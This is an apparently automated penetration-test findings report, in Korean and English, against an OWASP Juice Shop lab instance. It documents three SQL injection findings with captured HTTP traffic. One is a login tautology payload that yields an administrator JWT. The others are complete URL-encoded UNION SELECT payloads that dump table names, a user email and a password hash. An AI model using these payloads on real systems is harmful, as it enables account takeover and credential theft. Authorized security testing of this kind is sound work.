# 실험 #003 발견 취약점 티켓 상세 (Task #4 · #5)

총 **3건**의 취약점이 기록되었습니다.

---

<a id="finding-14"></a>
## Finding #14 (Task #4): SQL injection in login bypasses authentication and issues administrator JWT

| 항목 | 값 |
|---|---|
| **심각도 (Severity)** | 🔴 Critical |
| **취약점 분류 (`vulnclass`)** | `sql_injection` |
| **검증 상태** | `verified` (POE Level `4`) |
| **탐지 워커** | `work#1` |
| **발견 시각 (UTC)** | `2026-12-29T02:06:40.596281+00:00` |

### 요약 (Summary)

An unauthenticated attacker can inject an SQL tautology into the login email field and receive an administrator-authenticated JWT despite supplying an incorrect password, achieving administrator account takeover.

### 재현 증거 (Evidence)
```text
Proof basis: executed-live. Anonymous POST /rest/user/login with email `' OR 1=1-- ` and a deliberately incorrect password returned HTTP 200 and an authentication object identifying `umail` as `admin@juice-sh.op` and `bid` as 1 (exchange 1798509969-1583; repeated 1798509986-1602). `verify_sqli` independently confirmed error-based SQL injection: unbalanced quote produced HTTP 500/sqlite_error and a balanced quote returned the ordinary 401 response twice (exchange IDs 1798509964-1570 through 1798509964-1574). Measured outcome: 2 of 2 tautology login attempts issued admin-authentication responses; 0 of 1 regular invalid credential baseline succeeded. The request required no prior account/session and wrong password; the attacker can impersonate the administrator with the issued JWT. GET /api/Users without credentials returned 401 (1798509949-1556), and tested modified/invalid bearer tokens also received 401, so this finding does not claim broad user-list disclosure. Scope: only in-scope `http://192.168.75.31:3001/rest/user/login`.
```

### 캡처된 HTTP 트래픽 증거 (5건)

| 역할 | Method | URL | Status | Req/Resp (bytes) | 메모 |
|---|---|---|---|---|---|
| `proof` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `200` | 56 / 784 | Tautology login yielded HTTP 200 and administrator identity/token; first successful proof |
| `verification` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `200` | 56 / 784 | Repeat of tautology login again yielded HTTP 200 and administrator identity/token |
| `baseline` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `401` | 67 / 26 | Regular invalid credentials baseline returned 401 |
| `baseline` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `401` | 69 / 26 | Normal invalid login is rejected with HTTP 401; comparison baseline for bypass. |
| `supporting` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `500` | 68 / 1242 | Unbalanced quote triggers SQLite SQL syntax error and exposes concatenated query, corroborating SQL injection. |

---

<a id="finding-15"></a>
## Finding #15 (Task #5): Unauthenticated SQL injection authentication bypass to administrator

| 항목 | 값 |
|---|---|
| **심각도 (Severity)** | 🔴 Critical |
| **취약점 분류 (`vulnclass`)** | `sql_injection` |
| **검증 상태** | `unverified` (POE Level `3`) |
| **탐지 워커** | `planner` |
| **발견 시각 (UTC)** | `2026-12-29T03:32:09.224215+00:00` |

### 요약 (Summary)

An unauthenticated attacker can inject a SQL tautology into the login email field and receive an administrator JWT despite submitting an invalid password. The token exposes 24 user records through the protected /api/Users endpoint, including roles and non-empty deluxeToken values.

### 재현 증거 (Evidence)
```text
Intent #767 independently tested POST http://192.168.75.31:3001/rest/user/login. With email payload `' OR 1=1-- ` and a deliberately invalid password, the response was HTTP 200 and authenticated principal admin@juice-sh.op (bid 1), with a JWT present; the ordinary admin email with the same wrong password returned 401. Verification exchanges: 1798515069-1678 and 1798515070-1681 (injected success); control exchange 1798515066-1673. Anonymous GET /api/Users returned 401, while replaying the endpoint request with the issued bearer token returned HTTP 200 and 24 user records, including role values and non-empty deluxeToken fields in four records (exchanges 1798515075-1689 and 1798515075-1690; anonymous baseline 1798515057-1666). Fact #771 contains the verified task activity details. This is an unauthenticated SQL-injection authentication bypass yielding administrator account takeover and access to other users' records. No source file/line was identified by the worker.
```

### 검증 노트
quote not found in bound evidence: HTTP/1.1 200 OK

### 캡처된 HTTP 트래픽 증거 (5건)

| 역할 | Method | URL | Status | Req/Resp (bytes) | 메모 |
|---|---|---|---|---|---|
| `baseline` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `401` | 61 / 26 | Control: ordinary admin email with invalid password was rejected (401). |
| `proof` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `200` | 53 / 784 | Proof: unauthenticated tautology email with invalid password returned administrator authentication token (200). |
| `proof` | `POST` | `http://192.168.75.31:3001/rest/user/login` | `200` | 56 / 784 | Supporting proof: authenticated token obtained through injection accessed user-list endpoint (200). |
| `verification` | `GET` | `http://192.168.75.31:3001/api/Users` | `200` | 0 / 784 | Impact verification: /api/Users returned user records to the injected administrator session (200). |
| `baseline` | `GET` | `http://192.168.75.31:3001/api/Users` | `401` | 0 / 245 | Anonymous access control baseline: same user-list endpoint returned 401 without Authorization header. |

---

<a id="finding-16"></a>
## Finding #16 (Task #5): Unauthenticated SQL injection in product search exposes user credential data

| 항목 | 값 |
|---|---|
| **심각도 (Severity)** | 🟠 High |
| **취약점 분류 (`vulnclass`)** | `sql_injection` |
| **검증 상태** | `verified` (POE Level `3`) |
| **탐지 워커** | `work#1` |
| **발견 시각 (UTC)** | `2026-12-29T03:32:57.91819+00:00` |

### 요약 (Summary)

An unauthenticated attacker can use UNION SQL injection in the product-search q parameter to query SQLite and retrieve user credential fields; live requests extracted one user's email and password hash and counted 25 Users rows, independently of the login SQL injection.

### 재현 증거 (Evidence)
```text
Proof basis: executed-live. Anonymous GET /rest/products/search UNION queries returned sqlite_master table names (traffic 1798515119-1721), a Users row count of 25 (1798515119-1722), one Users email value (1798515120-1726), and one Users.password value which was a 32-character hash (1798515120-1727). The response mapped the selected database values into a product-shaped JSON record. Malformed UNION requests returned SQLite errors disclosing the interpolated SQL (1798515102-1704, 1798515107-1715). Measured: 1 user email and 1 password hash read; count query returned 25 Users rows. The returned credential values are intentionally redacted here. This distinct anonymous search SQL injection exposes credentials beyond the separate /rest/user/login authentication-bypass root cause. No further probes were performed after the planner's gate instruction.
```

### 캡처된 HTTP 트래픽 증거 (5건)

| 역할 | Method | URL | Status | Req/Resp (bytes) | 메모 |
|---|---|---|---|---|---|
| `supporting` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=xyz%25%27%20AND%201%3D0%29%29%20UNION%20SELECT%20999%2C%27INJECTED_ROW%27%2C%27controlled%27%2C1%2C1%2C%27x%27%2C%272020%27%2C%272020%27%2CNULL--%20` | `500` | 0 / 617 | Anonymous malformed UNION exposes SQLite SQL error, confirming backend query construction. |
| `proof` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=xyz%25%27%20AND%201%3D0%29%29%20UNION%20SELECT%20999%2C%28SELECT%20group_concat%28name%29%20FROM%20sqlite_master%20WHERE%20type%3D%27table%27%29%2C%27schema%27%2C1%2C1%2C%27x%27%2C%27%5B%5D%27%2C%272020%27%2C%272020%27%2CNULL--%20` | `200` | 0 / 443 | Successful anonymous UNION query enumerates SQLite table names. |
| `proof` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=xyz%25%27%20AND%201%3D0%29%29%20UNION%20SELECT%20999%2C%28SELECT%20COUNT%28%2A%29%20FROM%20Users%29%2C%27Users%20row%20count%27%2C1%2C1%2C%27x%27%2C%27%5B%5D%27%2C%272020%27%2C%272020%27%2CNULL--%20` | `200` | 0 / 196 | Successful scalar subquery measures the Users table at 25 rows. |
| `proof` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=xyz%25%27%20AND%201%3D0%29%29%20UNION%20SELECT%20999%2C%28SELECT%20email%20FROM%20Users%20LIMIT%201%29%2C%27email%27%2C1%2C1%2C%27x%27%2C%27%5B%5D%27%2C%272020%27%2C%272020%27%2CNULL--%20` | `200` | 0 / 204 | Successful scalar subquery returns a selected Users email field. |
| `proof` | `GET` | `http://192.168.75.31:3001/rest/products/search?q=xyz%25%27%20AND%201%3D0%29%29%20UNION%20SELECT%20999%2C%28SELECT%20password%20FROM%20Users%20LIMIT%201%29%2C%27hash%27%2C1%2C1%2C%27x%27%2C%27%5B%5D%27%2C%272020%27%2C%272020%27%2CNULL--%20` | `200` | 0 / 217 | Successful scalar subquery returns a selected Users password hash field; value omitted from report text. |

---
